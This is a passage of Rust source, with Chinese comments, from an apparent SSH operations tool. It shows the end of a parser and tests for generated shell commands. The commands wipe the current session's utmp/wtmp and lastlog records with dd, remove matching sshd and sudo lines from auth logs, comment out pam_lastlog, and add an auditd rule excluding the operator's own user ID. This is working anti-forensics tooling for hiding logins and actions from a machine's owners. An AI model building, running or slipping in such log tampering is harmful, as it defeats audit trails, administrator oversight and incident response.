        // 附带脱敏后的首段诊断输出，便于排查远端 shell/权限报错原因。
        let snippet: String = out
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty() && !l.starts_with("__FP="))
            .collect::<Vec<_>>()
            .join(" | ")
            .chars()
            .take(160)
            .collect();
        return Err(if snippet.is_empty() {
            format!("清理输出缺少验证信息（退出码 {code}），无法确认清理结果")
        } else {
            format!("清理输出缺少验证信息（退出码 {code}，远端输出：{snippet}）")
        });
    }
    if available.iter().all(|c| *c == 0) {
        Ok(format!(
            "本会话指纹条目已就地抹除（line/user/host 字段清零，文件长度不变）；\
             who/last 验证通过{note}"
        ))
    } else {
        let who = who_left.map(|c| c.to_string()).unwrap_or("N/A".into());
        let last = last_left.map(|c| c.to_string()).unwrap_or("N/A".into());
        Err(format!(
            "清理未完全生效：who 剩 {who} 条 / last 剩 {last} 条（退出码 {code}）{note}"
        ))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn awk_scripts_contain_no_single_quotes() {
        // UTMPCLEAN_AWK / BTMPCLEAN_AWK 会被直接拼入 shell 的 awk '...' 单引号字面量中，
        // 哪怕注释里出现英文撇号（如 isn't / column's）都会提前闭合单引号导致 bash 语法错误（退出码 2）。
        assert!(
            !UTMPCLEAN_AWK.contains('\''),
            "UTMPCLEAN_AWK must not contain single quotes"
        );
        assert!(
            !BTMPCLEAN_AWK.contains('\''),
            "BTMPCLEAN_AWK must not contain single quotes"
        );
        assert!(
            !FALLBACK_CLEANUP_PY.contains('\''),
            "FALLBACK_CLEANUP_PY must not contain single quotes"
        );
    }

    #[test]
    fn generated_shell_commands_pass_bash_syntax_check() {
        use std::io::Write;
        use std::process::{Command, Stdio};

        let cmds: &[(&str, String)] = &[
            ("audit_status", audit_status_command()),
            ("cleanup_capability", cleanup_capability_command()),
            ("disable_lastlog_root", disable_lastlog_command(false)),
            ("disable_lastlog_sudo", disable_lastlog_command(true)),
            (
                "audit_exclude_root",
                audit_exclude_self_command(1000, false),
            ),
            ("audit_exclude_sudo", audit_exclude_self_command(1000, true)),
            ("restore_root", restore_command(false)),
            ("restore_sudo", restore_command(true)),
            ("auto_cleanup_root", auto_cleanup_command(false)),
            ("auto_cleanup_sudo", auto_cleanup_command(true)),
            (
                "auto_cleanup_fallback_root",
                auto_cleanup_fallback_command(false),
            ),
            (
                "auto_cleanup_fallback_sudo",
                auto_cleanup_fallback_command(true),
            ),
        ];

        // 若本机存在 bash（Linux/macOS/WSL/Git Bash），用真实的 `bash -n` 逐条做语法校验。
        let has_bash = Command::new("bash")
            .arg("--version")
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        if !has_bash {
            return;
        }
        for (name, script) in cmds {
            let mut child = Command::new("bash")
                .arg("-n")
                .stdin(Stdio::piped())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .spawn()
                .expect("spawn bash -n");
            child
                .stdin
                .as_mut()
                .unwrap()
                .write_all(script.as_bytes())
                .expect("write script");
            let out = child.wait_with_output().expect("wait bash -n");
            assert!(
                out.status.success(),
                "bash -n failed for {name}: {}",
                String::from_utf8_lossy(&out.stderr)
            );
        }
    }

    const STATUS_SAMPLE: &str = "\
__SSH_CONN=203.0.113.7 51234 10.0.0.1 22
__SSH_CLIENT=203.0.113.7 51234 22
__UID=1000
__USER=operator
__SUDO=1
12:session    required     pam_lastlog.so
14:session    optional     pam_lastlog.so quiet
__AUDITCTL=1
No rules
-a never,exit -F arch=b64 -S all -F auid=0
-a exclude,always -F auid=1000
";

    #[test]
    fn parse_status_full() {
        let st = parse_audit_status(STATUS_SAMPLE);
        assert_eq!(st.uid, Some(1000));
        assert_eq!(st.username, "operator");
        assert!(st.sudo);
        assert!(st.pam_sshd_present);
        assert_eq!(st.lastlog_lines.len(), 2);
        assert!(st.lastlog_active);
        assert!(st.auditctl);
        assert_eq!(st.audit_rules.len(), 3);
        assert!(st.audit_exclude_self);
        assert_eq!(st.login_ip, "203.0.113.7");
    }

    #[test]
    fn login_ip_prefers_connection_and_falls_back_to_client() {
        assert_eq!(
            parse_login_ip("__SSH_CONN=198.51.100.9 40000 10.0.0.2 22\n__SSH_CLIENT=198.51.100.9 40000 22\n"),
            "198.51.100.9"
        );
        assert_eq!(
            parse_login_ip("__SSH_CONN=\n__SSH_CLIENT=198.51.100.10 40000 22\n"),
            "198.51.100.10"
        );
        assert_eq!(parse_login_ip("__SSH_CONN=\n__SSH_CLIENT=\n"), "");
        // 轻量查询命令本身不含 sudo / 写入动作。
        let cmd = login_info_command();
        assert!(cmd.contains("SSH_CONNECTION"));
        assert!(cmd.contains("SSH_CLIENT"));
        assert!(!cmd.contains("sudo"));
    }

    #[test]
    fn parse_status_no_pam_no_audit() {
        let st =
            parse_audit_status("__UID=0\n__USER=root\n__SUDO=0\n__NO_PAM_SSHD__\n__AUDITCTL=0\n");
        assert_eq!(st.uid, Some(0));
        assert!(!st.pam_sshd_present);
        assert!(!st.lastlog_active);
        assert!(!st.auditctl);
        assert!(!st.audit_exclude_self);
    }

    #[test]
    fn parse_status_commented_lastlog_is_inactive() {
        let st = parse_audit_status(
            "__UID=1000\n__USER=u\n__SUDO=0\n12:#session required pam_lastlog.so\n__AUDITCTL=0\n",
        );
        assert!(!st.lastlog_active);
    }

    #[test]
    fn commands_carry_elevation() {
        assert!(disable_lastlog_command(true).contains("sudo -n "));
        assert!(!disable_lastlog_command(false).contains("sudo"));
        assert!(audit_exclude_self_command(1000, true).contains("auid=1000"));
        // restore 首段现为整包 sh -c(argv 传参),不再以裸 test -f 开头。
        assert!(restore_command(false).contains("\"$2\" && cp -a"));
    }

    #[test]
    fn disable_lastlog_command_shape() {
        let cmd = disable_lastlog_command(false);
        // 三段：备份 → awk 重写 → 回读 grep。
        // 备份段整包 sh -c,路径经 argv($1/$2)传入。
        assert!(cmd.contains("test -e \"$2\" || cp -a \"$1\" \"$2\""));
        // awk 现嵌于 sh -c 双引号内(转义版:awk 收到 $0)。
        assert!(
            cmd.contains("awk ") && cmd.contains("/pam_lastlog/") && cmd.contains("\"$1.jsh\"")
        );
        assert!(cmd.contains("mv \"$1.jsh\" \"$1\""));
        assert!(cmd.contains("printf '__NO_LASTLOG__"));
    }

    #[test]
    fn disable_lastlog_roundtrip() {
        // 写入后的回读输出：两行均已注释 → 成功。
        let out = "12:#session    required     pam_lastlog.so\n14:#session    optional     pam_lastlog.so quiet\n";
        assert!(parse_disable_lastlog(0, out).is_ok());
        // 仍有一行未注释 → 失败。
        let bad = "12:#session required pam_lastlog.so\n14:session optional pam_lastlog.so quiet\n";
        assert!(parse_disable_lastlog(0, bad).is_err());
        // 文件里根本没有 pam_lastlog → 也算成功（grep 退出码 1）。
        assert!(parse_disable_lastlog(1, "__NO_LASTLOG__\n").is_ok());
    }

    #[test]
    fn audit_exclude_roundtrip() {
        let ok_out = "-a exclude,always -F auid=1000\n";
        assert!(parse_audit_exclude(1000, 0, ok_out).is_ok());
        assert!(parse_audit_exclude(1001, 0, ok_out).is_err());
        assert!(parse_audit_exclude(1000, 1, ok_out).is_err());
    }

    #[test]
    fn auto_cleanup_command_shape() {
        let cmd = auto_cleanup_command(false);
        // 指纹段：用户 / sshd pid / 源 IP（点分 + 小端十六进制）/ 本会话 pts。
        assert!(cmd.contains("SPID=$(ps -o ppid= -p $$"));
        assert!(cmd.contains("SRCH=$(printf '%s' \"$SRC\""));
        assert!(cmd.contains(r"$2 ~ /^pts\//"));
        // 纯 POSIX 工具面：od/awk/dd 扫描抹除，无 utmpdump / 无 python3。
        assert!(cmd.contains("od -v -x \"$F\""));
        assert!(cmd.contains("dd if=/dev/zero of=\"$F\" bs=1 seek=$((O+44))"));
        assert!(cmd.contains("conv=notrunc"));
        assert!(!cmd.contains("utmpdump"));
        assert!(!cmd.contains("python3"));
        // lastlog 槽清零走 dd（无解释器）。
        assert!(cmd.contains("of=/var/log/lastlog"));
        assert!(cmd.contains("bs=256 seek=\"$(id -u)\""));
        // auth：本会话 sshd 行 + 本会话 pts 行 + 工具自身 exec 无 tty 的 sudo 行。
        assert!(cmd.contains("sshd[$1]"));
        assert!(cmd.contains("TTY=$2"));
        assert!(cmd.contains("sudo: +$3 +: *TTY=unknown"));
        // 验证计数：PTS/SRC 反查缺失时 __NV__（不再按用户名近似，避免多会话误判）。
        assert!(cmd.contains("__WHO_LEFT=%s"));
        assert!(cmd.contains("__LAST_LEFT=%s"));
        assert!(!cmd.contains("|| echo \"$U\""));
        let elev = auto_cleanup_command(true);
        assert!(elev.contains("sudo -n dd if=/dev/zero"));
        assert!(elev.contains("sudo -n sh -c"));
        // 提权只能贴在命令上：`sudo -n for/test/dd 只读` 都是 shell 语法错误或语义错位。
        assert!(!elev.contains("sudo -n for "));
        assert!(!elev.contains("sudo -n test "));
        // root 路径无提权前缀（AUTH 过滤模式里的 "sudo: $3 : TTY=unknown" 除外）。
        assert!(!cmd.contains("sudo -n"));
    }

    #[test]
    fn cleanup_capability_roundtrip() {
        // 轻量探测：零执行痕迹（无 sudo -n true / 无 auth.log 副作用）。
        let cmd = cleanup_capability_command();
        assert!(cmd.contains("__UID=%s"));
        assert!(cmd.contains("test -w /var/log/wtmp"));
        assert!(!cmd.contains("sudo"));
        // root → 直接执行；非 root → 恒走 sudo -n（NOPASSWD 由执行自证）。
        assert!(!parse_cleanup_capability(
            "__UID=0
__WTMP_W=1
"
        ));
        assert!(parse_cleanup_capability(
            "__UID=1000
__WTMP_W=0
"
        ));
        // 探测输出缺失（连接异常）→ 保守按需提权处理。
        assert!(parse_cleanup_capability(""));
    }

    #[test]
    fn auto_cleanup_roundtrip() {
        // 验证计数全零 → 成功。
        let ok = "__FP=u=op spid=1 src=10.0.0.5 pts=pts/3
__WHO_LEFT=0
__LAST_LEFT=0
";
        let detail = parse_auto_cleanup(0, ok).unwrap();
        assert!(detail.contains("就地抹除"));
        assert!(detail.contains("验证通过"));
        // who 仍有残留 → 失败。
        let bad = "__WHO_LEFT=1
__LAST_LEFT=0
";
        assert!(parse_auto_cleanup(0, bad).is_err());
        // last 有残留 → 失败。
        let bad2 = "__WHO_LEFT=0
__LAST_LEFT=2
";
        assert!(parse_auto_cleanup(0, bad2).is_err());
        // 输出既无计数也无 __NV__ → 无法确认，绝不假成功。
        assert!(parse_auto_cleanup(0, "").is_err());
        assert!(parse_auto_cleanup(1, "__FP=x").is_err());
        // 目标缺 who/last（__NV__）→ 成功但如实标注无法事实验证。
        let nv = "__WHO_LEFT=__NV__
__LAST_LEFT=__NV__
";
        let detail = parse_auto_cleanup(0, nv).unwrap();
        assert!(detail.contains("who 不可用"));
        assert!(detail.contains("last 不可用"));
        // 混合：last 可用且为 0、who 不可用 → 成功 + 标注。
        let mixed = "__WHO_LEFT=__NV__
__LAST_LEFT=0
";
        let detail = parse_auto_cleanup(0, mixed).unwrap();
        assert!(detail.contains("who 不可用"));
        // lastlog 清零失败 → 成功但如实标注。
        let ll = "__NO_LL__
__WHO_LEFT=0
__LAST_LEFT=0
";
        let detail = parse_auto_cleanup(0, ll).unwrap();
        assert!(detail.contains("lastlog 槽清零失败"));
    }

    #[test]
    fn restore_roundtrip() {
        let ok = "__PAM_RESTORED__\n__AUDIT_DROP_ATTEMPTED__\n12:session required pam_lastlog.so\nNo rules\n";
        assert_eq!(
            parse_restore(Some(1000), 0, ok).unwrap(),
            "pam已恢复备份，auditd 排除规则已删除"
        );
        let still = "__AUDIT_DROP_ATTEMPTED__\n-a exclude,always -F auid=1000\n";
        assert!(parse_restore(Some(1000), 0, still).is_err());
    }
}
